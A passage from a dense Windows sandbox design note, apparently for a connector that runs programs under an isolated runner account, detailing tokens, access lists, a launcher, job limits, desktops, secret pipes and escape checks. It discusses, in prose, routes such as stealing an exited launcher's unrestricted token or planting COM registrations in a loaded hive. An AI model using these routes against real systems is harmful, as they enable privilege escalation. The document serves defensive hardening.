SID>)(A;;GA;;;SY)(A;;0x121001;;;<service>)(A;;0x100000;;;OW)`, with no entry for the runner's SID (measured: read back before the create exactly as set, with no user SID, and the launcher's loader threads at `main` carry it, self-reported; the logon SID's entry must stay: without it the launcher dies before `main`, exit 0xc0000142, and with no logon SID entry on its default, process and first-thread lists it never runs, #77 rounds 5b and 5d, GC #22492, #22556); the run folders granted to the logon SID, with propagation (inputs written into `work/in/` before the grant get it that way), `secret/` excepted (it and its file get no logon SID entry until the last step); the run's empty `key/` folder for the runner-owned key file (note §2: its own protected list); the report pipe and, for an `env` secret or the runner-owned key file, the secret pipe, each created with a protected list naming the logon SID; the check that the runner's hive (`HKU\<runner SID>` and its `_Classes`) is not loaded, a run being refused while it is (note §2; only `ERROR_FILE_NOT_FOUND` on opening both keys counts as not loaded, and anything else refuses the run (the not-loaded result is design, not measured); this is the first of the three hive checks, the others before the secret-pipe write and just before the program's resume; measured, #77 round 5b item 28: a loaded hive becomes the run's `HKCU`, and the service's open of it answers `ERROR_ACCESS_DENIED`; the text is owed to the owner); a durable "launcher being created, slot N" record in the service's state; then, with `SeAssignPrimaryTokenPrivilege` enabled for this call only, `CreateProcessAsUser` with the token: **suspended**, `lpDesktop` the run's own desktop (never null), `lpCurrentDirectory` the launcher's own administrator-only folder (never a run folder), an environment block the service builds (`USERPROFILE`, `HOME`, `TEMP`, `TMP`, `APPDATA`, `LOCALAPPDATA` at the run's folders; measured: they point there and work), the launcher's process list in `lpProcessAttributes`, `D:P(A;;0x1fffff;;;<logon SID>)(A;;0x1fffff;;;SY)(A;;0x121001;;;<service>)(A;;0x100000;;;OW)`, and its first thread's in `lpThreadAttributes`, `D:P(A;;0x1fffff;;;<logon SID>)(A;;0x1fffff;;;SY)(A;;0x100802;;;<service>)(A;;0x100800;;;OW)` (measured: they read back as passed, the suspend count was 1, and an earlier logon of the runner was refused every open of the launcher at every stage; both lists, and the default list, grant the logon SID the program holds too, so the program is never resumed while the launcher exists, below; the launcher's process, first thread and token are owned by the runner's user SID, #77 round 5b item 26), `PROC_THREAD_ATTRIBUTE_JOB_LIST` naming the run's job, so the launcher is in its job from creation (measured, round 5b item 24), and its standard handles passed with `STARTF_USESTDHANDLES` and `PROC_THREAD_ATTRIBUTE_HANDLE_LIST` limited to them (inheritable duplicates of the three pipe ends, made for this call alone and closed after it); the launcher's process id and creation time written into the record right after the create returns; the launcher's place in its job checked (`IsProcessInJob`; if it fails, the suspended launcher is ended through the create's handle and its end confirmed by a wait on that handle); the record cleared only after that check succeeded or that end was confirmed, otherwise kept with the slot out of use; the token handle closed; the launcher resumed, its `ResumeThread` count checked (1 expected, else "the resume"). Every process creation by the service, in either slot, passes a `PROC_THREAD_ATTRIBUTE_HANDLE_LIST`, so a create in the other slot cannot inherit this run's stdio duplicates. **The job is mandatory** (the service cannot end a program without it, measured), with no breakaway and the UI limits `JOB_OBJECT_UILIMIT_HANDLES`, `GLOBALATOMS`, `DESKTOP`, `READCLIPBOARD`, `WRITECLIPBOARD`, `EXITWINDOWS`, `SYSTEMPARAMETERS` and `DISPLAYSETTINGS`, set when the job is made, before the logon (measured: CreateDesktop is denied only with them, and global atoms are separate only with them); a run whose job or limits cannot be set is refused. (b) **The launcher locks its own token** and sets no process or thread list of its own (its process and first thread got their lists at creation, and every thread it makes gets the service-set default list): the token's list becomes SYSTEM full plus OWNER RIGHTS with only TOKEN_QUERY and Administrators TOKEN_QUERY (`(A;;0x8;;;BA)`, for the elevated sweep, note §2); the launcher's token is owned by the runner, so OWNER RIGHTS applies to it (measured, #77 round 5b item 26; the kernel also gives Administrators TOKEN_QUERY on it). Measured (0.1.19, the seclogon path): without the launcher's locks the program could open the launcher's process (VM_WRITE, CREATE_THREAD, WRITE_DAC) and token (DUPLICATE, IMPERSONATE, READ_CONTROL, WRITE_DAC, WRITE_OWNER) and copy its unrestricted token, even after the launcher had exited and the service had closed its handles to it (something kept the dead launcher's object alive; not a conhost; the holder is unknown). On this path any other logon of the runner gets no open of the launcher (measured: every open of the launcher's process and threads refused at every stage); the program holds the logon SID the launcher's lists grant, so it stays suspended until the service has closed every handle to the launcher and confirmed it gone, after which every open of the launcher by the program fails (measured, round 5e); the token lock is kept as a second barrier. (c) The launcher opens and holds `cwd` (§4.9), and (0.1.27, owner decision a, GC #24192) one entry in it, and builds a **restricted token from its own token** with `CreateRestrictedToken`, from the token handle opened before its lock: every privilege removed but `SeChangeNotifyPrivilege`; the batch logon gives no INTERACTIVE group (measured), so the INTERACTIVE deny-only step of the seclogon path is not needed; LOCAL and CONSOLE LOGON are present (measured); **the lead's call (design, to be measured in #77):** CONSOLE LOGON is made deny-only in the restricted token and LOCAL kept, with git, node, python and ssh measured unaffected. It sets the restricted token's default list and own list (below), then starts the program with `CreateProcessAsUser` on that token: **suspended, `DETACHED_PROCESS`**, with `PROC_THREAD_ATTRIBUTE_HANDLE_LIST` limited to the standard handles, in the held folder, with the environment block it builds (holding an `env` secret, if that is the way, (d)), and with the program's process list in `lpProcessAttributes`, `D:P(A;;0x1fffff;;;<logon SID>)(A;;0x1fffff;;;SY)(A;;0x101051;;;<service>)(A;;0x100000;;;OW)` ((0.1.27) the service's entry adds `PROCESS_VM_READ` and `PROCESS_DUP_HANDLE` for the working-folder checks, note 0.1.7 §3 (c); a test reads the list back as set), and its first thread's in `lpThreadAttributes`, `D:P(A;;0x1fffff;;;<logon SID>)(A;;0x1fffff;;;SY)(A;;0x100802;;;<service>)(A;;0x100800;;;OW)` (the service needing THREAD_SUSPEND_RESUME, 0x2, to resume it; not through the default list, since 0x2 on a process is CREATE_THREAD), so no other logon can open the first thread beyond `SYNCHRONIZE|THREAD_QUERY_LIMITED_INFORMATION` (information only, note §2; measured: an earlier logon was refused `THREAD_RESUME` on it, and the service's resume saw a count of 1; at 915199b, before lists at creation, an earlier logon had resumed it before the service's checks). The program token's default list grants the logon SID and SYSTEM full (`GENERIC_ALL`, mapped per object type), the service 0x101001, Administrators 0x8 and `OWNER RIGHTS` 0x100000; it applies to the program's later threads and to objects the program creates without an access list; that is harmless. **Said plainly:** measured on this path with the probe's `OWNER RIGHTS` 0x101000 in that list, any logon of the runner can open the program's process query-limited (`OpenProcessToken` on it refused, measured at 915199b), and 0x1000 on a later thread is `THREAD_RESUME` (inferred from the mask); 0x100000 removes both (design; #77 round 5b item 22); if the service needs the query-limited open, it holds it through its own entry (0x101001). Under the program token's own list below, `OWNER RIGHTS` 0x8 lets a logon of the runner that holds a process handle open the token for `TOKEN_QUERY` (information only; re-measured with item 22). The program token's own list is exactly `D:P(A;;0xf01ff;;;SY)(A;;0xf01ff;;;<logon SID>)(A;;0x8;;;OW)(A;;0x8;;;BA)` (`TOKEN_ALL_ACCESS` to SYSTEM and the logon SID, `TOKEN_QUERY` to `OWNER RIGHTS` and Administrators; design), set on the restricted token before `CreateProcessAsUser` and read back per run from the program's actual primary token: with the program still suspended, the launcher opens that token through the logon SID's entry (`READ_CONTROL|WRITE_DAC`), reads its list and sets it there if it is not exactly that list; a failure refuses the run as "an access list", with the program not reported; the result is in the report. (d) The launcher reports the program's process and thread ids and the run's logon SID, read from its own token's groups through the token handle it opened before its lock, and **exits**. **For an `env` secret and the runner-owned key file only** (the program's environment being fixed at `CreateProcessAsUser`, and the key file written before the program exists), the launcher first reports its logon SID and the results of its steps so far and waits; the service compares the SID with the token's, runs the hive check before the pipe write, and writes the value to the secret pipe (below), once, only if that early report shows every step succeeded, the SID matched and that check passed, then closes the pipe, before the program's resume; the launcher builds the environment block (`env`) or writes the key file with `CREATE_NEW` in `key/` (note §2), starts the program and wipes its copy; said plainly, the value is then in the launcher's memory until it exits, no process outside the run can open the launcher (measured for an earlier logon), and the program, which holds the logon SID the launcher's lists grant, stays suspended until the launcher is confirmed gone (measured, round 5e); the key file is on disk from the launcher's write, before the launcher-gone check (note §2 step 9) and the late checks, refused runs included (note §2). The service waits for the launcher's exit, reads its exit code through the launcher's creation handle, then closes its handles to it, and **waits until the job's process list is exactly the program** (the belt; the GUI-subsystem launcher has no conhost). **The service resumes the program only if the launcher's exit code, read through its creation handle before that handle is closed, is 0**; only a holder of a launcher handle with `PROCESS_TERMINATE` could forge a 0 (`TerminateProcess(…, 0)`), and on this path that is SYSTEM, the service and an administrator holding `SeDebugPrivilege` (trusted), nobody outside the run (an earlier logon is refused every open, measured; the program holds the logon SID the launcher's lists grant, but it is suspended until the launcher is confirmed gone, and then cannot open it, measured, round 5e). For the runner-owned key file it then makes the `key/` entry removal (above). It compares the reported logon SID with the one it read from the token, checks `GetProcessIdOfThread(th) == pid`, `IsProcessInJob`, and the program's image (`QueryFullProcessImageNameW`, measured possible) against the pinned file (§4.9; the service's own read of the image decides; the launcher's check is a pre-check), runs the last hive check (only `ERROR_FILE_NOT_FOUND` on both keys passes), and then, by the secret's way: for `file`, as the last step before its `ResumeThread`, grants `secret/` and its file (read only) or writes the file then; then it resumes the program; for `stdin`, it writes the program's standard input only after that resume (the launcher never needs either); for the runner-owned key file, nothing is granted last: the key has been on disk since the launcher's write, before the launcher-gone check (note §2 step 9) and the late checks, so a run refused at one of them had its key on disk too, until the delete at its end (note §2). The order (0.1.26) is: the job made, with its UI limits; the output pipes; `LogonUser`; the logon SID read from the token; the desktop and the station entry, for that logon SID; the token's default list; the folders' grant (not `secret/`); `key/` made, for the runner-owned key file; the report pipe and, for `env` or the key file, the secret pipe; the first hive check; the "launcher being created" record; `CreateProcessAsUser` of the launcher, suspended, with its lists and its job; the launcher's id and creation time written into the record; its place in its job checked and the record cleared; its resume; in the launcher, its token handle opened, its logon SID read, its token lock, `CreateRestrictedToken`, the program token's default list and own list, `cwd` held, (for `env` or the key file) its SID reported, matched by the service, the hive check before the secret-pipe write and the value received, (for the key file) the key written in `key/`, the program's start with its process and first-thread lists, (0.1.27) the held `cwd` handle duplicated into the program with `FILE_TRAVERSE|FILE_READ_ATTRIBUTES|SYNCHRONIZE` after an `AccessCheck` of those rights with the program's token (a failed duplicate is "the start"), the read-back of the program's actual token list (set there if it differs), the report, and its exit, with its exit code read (0 required); every handle the service holds to the launcher closed, with the server ends of the report pipe and, while open, the secret pipe, not the program's standard input or output (0.1.29: a pipe's server end keeps a reference to its exited client, measured, vettid/vettid-agent#90), and the launcher confirmed gone (**the launcher-gone check, note §2 step 9**: an open of its process id for `SYNCHRONIZE|PROCESS_QUERY_LIMITED_INFORMATION` fails with `ERROR_INVALID_PARAMETER`, or opens a process whose creation time differs from the one read right after the create; 0.1.29: while it finds the same creation time it reads again every 10 ms for up to 2 s, and a pass seen only after the 2 s refuses; any other result, the same creation time at the end of the 2 s, an unreadable one or another failed open (these two at once) included, refuses the run as "the lock", and the program is never resumed; said plainly, a process the service does not control that holds a launcher handle, such as an administrator's tool or a scanner, through the 2 s (0.1.29) keeps the launcher there and the run is refused, never resumed with the launcher reachable; the lead's design, GC #22558; measured, #77 round 5e at 9395247, GC #22597: the service's own two handles were the only holders, after the close every open of the launcher by the resumed program failed, and one stray handle made the run refuse; with the handles kept, the program took the exited launcher's unrestricted token, round 5d); for the key file, the `key/` entry removal (through a handle opened without following a link and checked to be a directory, not a reparse point, the list set and read back through it); the SID match; the thread, job and image checks; the last hive check; (0.1.27) the working-folder check through the held handle (note 0.1.7 §3 (c) (1), "the resume"); for `file`, the grant of `secret/` and its file (or the file's writing); the program's resume; (0.1.27) the working-folder check after the resume ((2), "the resume"); for `stdin`, standard input written; (0.1.27) at the run's end, the held folder's attributes read again ((3)). The launcher's earlier last act (re-setting its own threads' lists before it exits) is withdrawn: the launcher cannot run without the logon SID on its default list, and removing it from its process or first-thread list alone left its later threads open to the program (round 5d); the gone check above closes this instead. **Output:** the service creates the standard pipes and passes them to the launcher as its standard handles ((a)); the launcher passes them in the program's handle list; with `DETACHED_PROCESS` there is no console, and no conhost exists while the program runs (measured on the seclogon path by vettid/vettid-agent#60: the job holds only the program, and output from the launcher and the program reaches the service after the launcher exits; to be re-measured on this path). (e) §4.9's `AccessCheck` for read-only folders uses the **program's** token (restricted), not the launcher's. Measured: the launcher builds the restricted token and starts the program on it with `CreateProcessAsUser` without any privilege. **Order in the launcher (0.1.19, second review round):** after its token lock, `OpenProcessToken` on itself is denied (measured by vettid/vettid-agent#60), so it opens its token handle **before** the lock, with exactly the rights its later steps need, `TOKEN_DUPLICATE|TOKEN_QUERY|TOKEN_ASSIGN_PRIMARY|TOKEN_ADJUST_DEFAULT|WRITE_DAC|READ_CONTROL` (`CreateRestrictedToken` and `CreateProcessAsUser`, the restricted token's handle having the same rights as the handle it is built from, so the program token's default and own lists are set through it; the read of its logon SID; and the token's lock; design, the list not measured). **The launcher's conhost (0.1.19; measured by vettid/vettid-agent#60 at 380958b, on the seclogon path):** with `CREATE_NO_WINDOW` the launcher had a conhost holding a copy of its unlocked token. **Design (the lead's call):** the launcher is a **GUI-subsystem executable, built with `-ldflags -H=windowsgui`** (not a patched binary, which would break an Authenticode signature). It has no console and no conhost (measured with an equivalent subsystem-2 binary), and the handoff, the resume, the output and the report work the same (measured then). Fallbacks, if ever needed: `FreeConsole` ends the conhost at once (measured), or the launcher locks the conhost's process and token (measured). **The belt (keep):** the service resumes the program only once the job's process list is exactly the program. **The report channel (the lead's call, with the tightening):** a per-run named pipe the service creates after the logon and before the launcher: a random name of at least 48 bits, `FILE_FLAG_FIRST_PIPE_INSTANCE`, one instance, `PIPE_REJECT_REMOTE_CLIENTS`; its name is on the launcher's command line. It is created with a protected list granting the service and **that run's logon SID** only (0.1.26; before, the runner's SID), the logon SID with write-only rights (`FILE_WRITE_DATA|SYNCHRONIZE`; no `FILE_CREATE_PIPE_INSTANCE`, 0x4). The service checks that `GetNamedPipeClientProcessId` equals the launcher's process id, and the launcher opens the pipe with exactly `FILE_WRITE_DATA|SYNCHRONIZE` and `SECURITY_SQOS_PRESENT|SECURITY_IDENTIFICATION`, never `GENERIC_WRITE`: on a pipe GENERIC_WRITE includes 0x4 (FILE_APPEND_DATA, the same bit as `FILE_CREATE_PIPE_INSTANCE`), which the entry withholds, so the open would be refused. The launcher reports through it the `cwd` final path and whether it is listable, its token lock's result, and the program's process and thread ids (these four measured on the seclogon path, #60), the read-only `AccessCheck` result and the image's volume serial number and file index (§4.9), the run's logon SID and the result of each of its steps (the program token's own list and its read-back, the program's process and first-thread lists, and (0.1.27) the folder duplicate, its handle value in the program and `cwd`'s volume serial number and file index, and the held entry's kind, handle value and file id (its name read by the service through its own duplicate), or the reason none is held); for an `env` secret or the runner-owned key file its logon SID comes first, before the program starts (d). Measured on the seclogon path with the runner's entry (#60): another runner and a plain local user were refused both read and write; the rest is design. The report is a claim: the service verifies the ids through the job, `GetProcessIdOfThread`, the creation time and the image, and the logon SID against the token's. The standard handles are the program's alone. **The secret pipe (for an `env` secret and the runner-owned key file only; design):** a second per-run named pipe the service creates after the logon and before the launcher, written only by the service and read only by the launcher: a random name of at least 48 bits on the launcher's command line, `FILE_FLAG_FIRST_PIPE_INSTANCE`, the server end `PIPE_ACCESS_OUTBOUND`, byte mode, one instance, `PIPE_REJECT_REMOTE_CLIENTS`, **created with a protected list** (never the default) granting the service and that run's logon SID `FILE_READ_DATA|FILE_READ_ATTRIBUTES|SYNCHRONIZE`, nothing else, no entry added later; the launcher opens it with exactly that and `SECURITY_SQOS_PRESENT|SECURITY_IDENTIFICATION`; the service checks `GetNamedPipeClientProcessId` against the launcher's id and sends the value only if the launcher's early report shows every step succeeded and the SID matched (d); after its one write the service closes the pipe, before the program's resume (the program holds the same logon SID); the value is kept only in buffers that are wiped after use, in the service and in the launcher (in Go, never in a `string`); the pipe is not in the program's handle list. **Failure handling (the lead's call):** the launcher never starts the program unless its token lock and the program token's own list succeeded, and never reports the program unless the read-back of the program's actual token list succeeded (a failure is "an access list"); the program's process and first-thread lists are given in `CreateProcessAsUser` itself, so if they cannot be set the program is not created; and it reports each result. On any failure, or on a timeout, the service terminates the job, confirms it empty and closes it (which kills everything in it), removes the station entry and the desktop, and refuses the run with the NEW §11 text "The program could not be started safely (<step>)."; `status` and the Event Log name the step. **Which step is named (0.1.26):** a failed step the launcher reported, by its name, first; with no report at all, "the launcher's report"; a success report followed by an exit code other than 0 (a crash or a kill), "the lock"; a launcher not confirmed gone, "the lock". The failures covered: the launcher's token lock or an access list failing (with (0.1.27) the `AccessCheck` of the folder duplicate's three rights); the restricted token or `CreateProcessAsUser` failing; the launcher exiting without a report; ids that fail `GetProcessIdOfThread`, `IsProcessInJob` or the image check; the job not coming down to exactly the program within 5 s; `ResumeThread` returning a count other than 1; (0.1.27) the held folder's handle, or the held entry's (owner decision a, GC #24192), not duplicated into the program, the held entry's checks before the resume failing, a missing or invalid `cwd` file id or handle value in the report, a non-null working-folder slot before the resume, or the working-folder checks before or after the resume failing (note 0.1.7 §3 (c)); the program token's own list (set or read back) or the program's process or first-thread list failing; the reported logon SID differing from the token's (the grants removed and the job terminated, confirmed empty and closed; if a grant's removal fails, the slot's cleanup removes the folders, and the slot stays out of use if that fails); the grant to the secret (or its writing) failing; for an `env` secret or the key file, the launcher's early SID report missing or mismatched, the secret pipe's client not being the launcher, or the value's write failing; the launcher's write of the key file failing; the runner's hive found loaded, or any result other than not found, at the hive check before the secret-pipe write or the last one (refused with the hive's own text, owed); the `key/` entry removal failing; the launcher's exit code other than 0; the launcher not confirmed gone (still there 2 s after the service closed its handles and the report and secret pipes, 0.1.29; its creation time unreadable, or another failed open, access denied included). Then the slot goes through its usual cleanup. **The setup steps before the launcher starts (the lead's call):** the job with its UI limits, the desktop, the station entry, the output pipes, `LogonUser` (answered with §11's sign-in text), the token's logon SID (failing, or not exactly one `S-1-5-5-x-y` entry), the token's default list, a grant to a run folder, `key/`'s creation for the key file, the report pipe (its creation, or a client process id that is not the launcher's), the secret pipe for an `env` secret or the key file, the check that the runner's hive is not loaded (refused with its own text, owed to the owner, not with this one), `CreateProcessAsUser` of the launcher (which carries its lists and its job), and its place in its job. A failure in any of them refuses the run with the same NEW text, naming the step, and whatever was made is removed. **The step names (0.1.26):** each maps to a `<step>` name already in §11's approved entry, and no new member text is added: the token's logon SID (or not exactly one), the token's default list, a run folder's grant, `key/`'s creation, the `key/` entry removal, the program token's own list (set or read back), the secret's grant and (0.1.27) the folder duplicate's `AccessCheck` are "an access list"; (0.1.27) the duplicate of the held folder's handle, or of the held entry's, is "the start", and so is a listable folder that could not be listed; entries none of which can be held, one or more held open by someone else, are "the working folder in use" (§11 "Working folder in use"), and entries all denied to the program's token are "the working folder not openable" (§11 "Working folder not openable", GC #24385); an entry's `AccessCheck` that fails (a denial passes the entry over) is "an access list"; and the working-folder checks before and after the resume, a non-null slot, a missing `cwd` file id or handle value, a held entry whose ids or parent do not match, (0.1.28) a held entry whose kind changed as AGENT-SEPARATE-ACCOUNT 0.1.8 §3 (c) refuses (an ordinary entry now a reparse point, a `link` now ordinary or of an unmeasured class, a `link` not on NTFS by the service's own read; tested, with a `link` become another measured class accepted); and, with the link-holding code, tests that a link of an unmeasured class or off NTFS is never held (a folder of only such refuses "not openable"), that the program's copy of a link has `FILE_READ_ATTRIBUTES|SYNCHRONIZE` only, the ordinary order and the 4,096-link cap, and that the service refuses a report giving "only reparse points", and a report naming neither a held entry nor a reason are "the resume"; the launcher's token lock, an exit code other than 0 after a success report, and a launcher not confirmed gone are "the lock"; a failed `CreateProcessAsUser`, the service's of the launcher or the launcher's of the program, each carrying its lists, is "the start", and so are the secret's writing, the launcher's write of the key file and, for an `env` secret or the key file, the secret pipe's creation or client check and the value's write; the launcher's place in its job is "the job with its assignment and UI limits"; the SID mismatch, early or late, is "the launcher's report". If removing the 0x20060 station entry or closing the desktop after a run fails, the slot stays out of use and `status` names it. **Real tools** ran as the program under the lists of 0.1.19 (the seclogon path): git, node, npm (through `cmd.exe`), ssh and python (measured then); under the final folder lists of note §2 (wbl, the owner's choice on GC #23526; measured, #77 rounds 5f and 5g) git, node and Python (`tempfile.mkdtemp` included) work, and `ssh -i` works with a key file owned by the runner's user SID (measured with a probe program writing it; the launcher's write is design, and the way waits on the binding field owed to VAULT-MESSAGING, note §2). The secondary-logon service is no longer used for runs (0.1.26); the installer neither needs nor checks it, and §11's "Secondary logon not started" is withdrawn. A runner that cannot sign in is refused with the NEW text "The run account could not sign in" of §11, by Windows error number (1385, 1907 measured through seclogon; `LogonUser` is documented to return the same numbers; to be re-measured in #77; the 1385 reason is the owner's wording, a on GC #22441, §11; 1058 is given the "Windows error <number>" form). **Every handle the connector creates is non-inheritable**, but for the three duplicates of (a), inheritable for that one call. **The window station and desktop (measured):** the connector's virtual account cannot create a window station (access denied; a create with a null name returns the service's own), so there is no per-run window station. Each run gets its own **desktop in the service's window station**. The run's entry on that window station, for its logon SID (0.1.26), is **0x20060** (READ_CONTROL, WINSTA_ACCESSGLOBALATOMS, WINSTA_EXITWINDOWS), the measured minimum (0x37F, 0x2003A and 0x2005A fail), removed after the run; it is never 0xF037F, which would give WRITE_DAC and WRITE_OWNER on the shared station. The job's UI limits above stop clipboard, atom and handle sharing. The per-run desktop's access list is SYSTEM, the service's SID, and that run's logon SID (0.1.26; before, the runner's SID), with that entry exactly 0x83 (DESKTOP_READOBJECTS, DESKTOP_CREATEWINDOW and DESKTOP_WRITEOBJECTS; measured by vettid/vettid-agent#60 at 380958b as the narrowest that lets user32 and ole32 initialize: without READOBJECTS or WRITEOBJECTS user32 fails, and without CREATEWINDOW ole32 is refused; no standard right is needed, and HOOKCONTROL, JOURNALRECORD, JOURNALPLAYBACK, ENUMERATE, CREATEMENU and SWITCHDESKTOP are never granted). **Both grant the run's logon SID** (0.1.26; measured, #77 round 5b item 25: user32 and ole32 start in the launcher and its program, and an earlier logon of the runner is refused the station and the desktop): had they granted the runner's SID, a runner process outside a job could join the run's desktop and exchange window messages with the run's windows (same user and integrity, no UIPI; inferred). They are made after `LogonUser`, still before any process of the run exists. The desktop is closed after the run, and the connector creates no windows on the shared station. `lpDesktop` is never null: for `CreateProcessAsUser` a null desktop would put the launcher on the service's own desktop (documented, not measured). The launcher's token has BATCH, CONSOLE LOGON and LOCAL and no INTERACTIVE (measured); the program's has BATCH and LOCAL, CONSOLE LOGON deny-only, and no INTERACTIVE (design). **Said plainly:** Windows' default DCOM launch for "Interactive User" servers (a cross-session path to the member's session) and anything else granted to Interactive users are closed to both by the group's absence (measured on the seclogon path with INTERACTIVE deny-only; on this path inferred, to be re-measured in #77; no VettID access list uses Interactive users to mean the member). **It does not close every such server (measured):** a class with the machine's default launch permission is refused (0x80070005), but a class whose launch permission grants Authenticated Users, Everyone or Users passes the launch check (0x80080005, measured); treat it as launchable, as the Interactive User, in the member's session. Under the lists of 0.1.19 (note 0.1.3) the program could read the launcher's token groups through TOKEN_QUERY (inferred from the lock's grant, not measured), which is information only; on this path the launcher's lists grant the program's logon SID, but the program stays suspended until the launcher is confirmed gone (the launcher-gone check, note §2 step 9), after which the launcher and its token cannot be opened (measured, #77 round 5e). With a leaked password, console, RDP, network and `runas` sign-in are refused (#22440 a and the denies above); a batch logon as the runner, or a batch or S4U task, remains, and reaches what any standard local account reaches, the pairing's shares, what a run locks with its own explicit list under wbl (Python's private folders, explicit-list files and the runner-owned key file while it exists, as their owner; the owner's choice, GC #23526) and, while such a logon has it loaded, the runner's hive (a run is refused while it is loaded at any of the three hive checks; one loaded after the last check, during a run, is not covered); it is a new logon with a new logon SID, so it reaches nothing else of a run's, not the run's desktop or station entry (they grant the run's logon SID) and not the connector's keys (note §2). The service cannot see its processes, so they do not keep the slot out of use (note §3); the elevated `status` finds and ends them (below). Denying network logon blocks loopback NTLM as the runner (`\\localhost` shares, WMI over the network). The logon audit is documented to show type 4 (batch) logons for runs (not measured). The profile is never loaded, and `USERPROFILE`, `HOME`, `APPDATA`, `LOCALAPPDATA`, `TEMP` and `TMP` are fresh folders of that run, removed after it (measured on this path: they point there and work); the runner's hive is not loaded by a run, so `HKCU` is `.DEFAULT` (self-reported), and writes to it are refused (measured, #77 rounds 5c and 5d); **the hive loaded by another logon** (a task as the runner, or an administrator) would make a run's `HKCU` resolve to it, where planted per-user COM registrations or Python paths load code into the program (measured that the loaded hive becomes the run's `HKCU`, #77 round 5b item 28), so the service refuses a run while `HKU\<runner SID>` or its `_Classes` is loaded (fail secure; the text is owed). The run's `work/`, `tmp/`, `secret/` and, for the runner-owned key file, `key/` are under the service's state folder, with the access lists of note §2 (0.1.26: that run's logon SID, never the runner's SID; `secret/` read only, and `work/in/` read and execute only, each with its own protected list). The `--run-path` check is the full rule of §4.9 (the owner of each folder, the ACL rights of the 0.1.15 check at each level, inherit-only ACEs not counted, any SID other than Administrators, SYSTEM and TrustedInstaller, no exemption for the service's SID). After a run ends a slot is not used again until its job is terminated, confirmed empty and closed (0.1.26, note §2: the service cannot find a runner's processes by SID); each run's secret, folders, pipes, launcher and program are unreachable from other logons (but for what a run locks with its own list under wbl, and the runner-owned key file while it exists, note §2), granting that run's own logon SID, with every list set before or as its object is made (the owner's b, GC #21814). **The residual on this path (owner's a on #21985, #22106 and #22151, narrowed by #22326 a and #22341 a; note §2):** measured (#22418), an earlier logon of the same runner, in a loop from 8.9 ms before the launcher's resume for 8 s that covered the launcher's token lock (1,123 loops), opened 0 of 10 launcher threads for `THREAD_SET_CONTEXT` or `WRITE_DAC|READ_CONTROL` at any time and no process or thread of the launcher at any stage, and was refused `THREAD_RESUME` on the program's first thread; the same harness on the seclogon path opened 6 of 6 loader threads, and `MaxLoaderThreads=1` did not help; the launcher's loader and runtime threads carry the service's default list from their creation (self-reported, no user SID). What a process of that runner outside a job can still reach: files in the member's shared folders (note §6); the program's process, query-limited, until #77 round 5b item 22; the runner's hive while another logon has it loaded (measured, #77 round 5b item 28; a run is refused while it is loaded); what the run itself locks with an explicit list under wbl (Python's private folders, its own explicit-list files, and the ssh key while it exists; GC #23526); and with a leaked password a batch logon or a batch or S4U task (console, RDP, network and `runas` sign-in refused, #22440 a), whose new logon SID reaches nothing else of a run's; not the report or secret pipe (they name the logon SID only; design); anything else tried is measured closed. The ways out, with their status, are note §2's list (the seclogon-era ones labeled by commit and to be repeated on this path in #77): the job's breakaway closed (measured, #77 at 2a614e3, GC #21721); WMI and seclogon from a run closed (measured, #77 at d0da25d and fa3c14b); BITS and COM refused where tried (fa3c14b, 06f4230; with §3's launchable-class caveat); scheduled-task creation closed (measured, #77 at eb2e9ca) and existing task files closed by design (not measured, #21903); a Run key and a file in `C:\Users\Public` refused (GC #21721, 2a614e3); a leaked password not closed by the job (only a batch logon or task left to it); **a service crash during the launcher's create**: the launcher is in its kill-on-close job from creation (`PROC_THREAD_ATTRIBUTE_JOB_LIST`), so it is ended with the job; the durable record stays as a belt, and the record, with the launcher's id and creation time written right after the create returns, keeps that slot out of use; after a restart the service itself ends a recorded launcher that is still alive (it opens the id through its own 0x121001 entry, which holds `PROCESS_TERMINATE`, checks the creation time, ends it, confirms the end by a wait) and only then clears the record; "already gone" follows the launcher-gone check's rule (the open fails with `ERROR_INVALID_PARAMETER`, or opens a process with another creation time), and then the record is cleared without an end, while any other result keeps the slot out of use; if the end is not confirmed, or the record has no id (a crash before the create returned), the slot stays out of use until the elevated sweep has ended the slot's runner processes outside every job and cleared the record (design; this does not rely on the launcher's object owner; with `PROC_THREAD_ATTRIBUTE_JOB_LIST` the launcher is in its kill-on-close job from creation, so a crash leaves no moment outside a job, and the record is a belt); a route not listed, not known. Every list has a limited `OWNER RIGHTS` entry because without one the runner, as owner, keeps `READ_CONTROL|WRITE_DAC` (measured on the program, #21887); what the masks leave is information only (`SYNCHRONIZE`, and on a thread `THREAD_QUERY_LIMITED_INFORMATION`, through which an `OpenThreadToken` meets the impersonation token's own list; a token the program impersonates carries the program's default list, which gives another logon nothing). Each run has its own temporary folder, removed at the end, and every folder the service makes for a run (`work/` and `work/out/`, `tmp/`, `USERPROFILE`, `APPDATA`, `LOCALAPPDATA`) grants SYSTEM, Administrators and the service full control and that run's logon SID Modify (0x1301bf) inherit-only, to what is inside it, and on the folder itself list, add file, add subfolder, read and traverse without `DELETE` (0x1200af), so the program cannot rename a run folder out of cleanup's reach (measured, #77 round 5d), never the runner's SID, with an inherit-only `OWNER RIGHTS` entry of 0x120000 and an inherit-only `WRITE_DAC` for that run's logon SID only (wbl, the owner's choice on GC #23526; note §2; measured as this list, #77 round 5f at 6b5cfab: git, a commit included, node and Python, `tempfile.mkdtemp` included, work; an earlier logon of the runner is refused everything that keeps its inherited list and takes what the run locks with an explicit list), set before the launcher is created, and `work/in/` has its own protected list with the logon SID read and execute only, like `secret/`, set in the folders' grant and propagated to the inputs already written there; OpenSSH refuses a key file owned by the service or granted only to the logon SID (measured), so for ssh the runner-owned key file (note §2): for a `file` secret the item's binding marks as an ssh key (never the agent's request; the binding field is owed to VAULT-MESSAGING §10.11, and until it exists every `file` secret is the service's file, which OpenSSH refuses), the launcher receives the value over the secret pipe after the early SID match, as for `env`, and writes the key, before the program exists, in the run's `key/` folder, owned by the runner's user SID with read for that SID (design); the key is never placed in `work/out/` by the service or the launcher, and one the program moves or copies into the run's folders falls to their cleanup; a failed write is "the start"; the service gives the launcher the key file's full path in `key/` on its command line; `key/` is made for each run that takes this way (0.1.30) with `NtCreateFile` and `FILE_CREATE` (`FILE_DIRECTORY_FILE`, `FILE_OPEN_REPARSE_POINT`), relative to the service's held handle on the slot's folder; the create fails if anything is at that path and never follows a link ("an access list", the slot out of use until the start pass or the elevated repair has removed it), and removed with the run's folders, its list SYSTEM, Administrators and the service full control and the run's logon SID 0x100022 (`FILE_ADD_FILE`, `FILE_TRAVERSE`, `SYNCHRONIZE`) on the folder itself, and right after the launcher-gone check, before any other late check and the program's resume, the service makes the `key/` entry removal: it opens `key/` with `FILE_OPEN_REPARSE_POINT` and 